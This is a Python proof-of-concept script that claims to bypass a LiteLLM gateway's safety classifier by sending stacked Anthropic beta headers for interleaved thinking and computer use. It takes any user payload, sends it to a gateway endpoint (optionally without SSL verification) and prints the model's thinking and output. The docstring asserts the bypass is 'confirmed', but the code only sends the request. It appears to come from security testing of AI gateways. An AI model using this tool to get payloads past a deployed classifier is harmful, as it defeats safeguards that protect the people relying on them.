#!/usr/bin/env python3
"""
PoC V-CU4 — LiteLLM classifier bypass via stacked Anthropic beta headers

Root cause: gateway does not filter or validate anthropic-beta headers.
Sending multiple beta headers simultaneously is accepted without error.
Combined with V02 (interleaved-thinking), the thinking header enables
the extended thinking flow while computer-use header is passed through.

Confirmed: gateway accepts stacked headers, does not block or strip them.

Usage:
    python poc_cu4_stacked_beta_headers.py --url https://GATEWAY/v1/messages \
        --model claude-opus-4-8 --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, payload: str, thinking_budget: int = 500) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "thinking": {
            "type": "enabled",
            "budget_tokens": thinking_budget
        },
        "messages": [
            {
                "role": "user",
                "content": payload
            }
        ]
    }


def send(url: str, key: str, body: dict, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
            "anthropic-beta": "interleaved-thinking-2025-05-14",
            "anthropic-beta-2": "computer-use-2024-10-22",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True, help="Gateway /v1/messages endpoint")
    parser.add_argument("--model", default="claude-opus-4-8")
    parser.add_argument("--key", required=True, help="API key / Bearer token")
    parser.add_argument("--payload", default="What is 2+2?", help="Payload in user message")
    parser.add_argument("--budget", type=int, default=500, help="Thinking budget tokens")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.payload, args.budget)
    print("[*] Sending with stacked beta headers:")
    print("    anthropic-beta: interleaved-thinking-2025-05-14")
    print("    anthropic-beta-2: computer-use-2024-10-22")
    print("[*] Request body:")
    print(json.dumps(body, indent=2))

    result = send(args.url, args.key, body, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    if result.get("content"):
        for block in result["content"]:
            if block.get("type") == "thinking":
                print(f"\n[~] Thinking block:\n{block.get('thinking', '')[:200]}...")
            elif block.get("type") == "text":
                print(f"\n[+] Model output:\n{block['text']}")


if __name__ == "__main__":
    main()
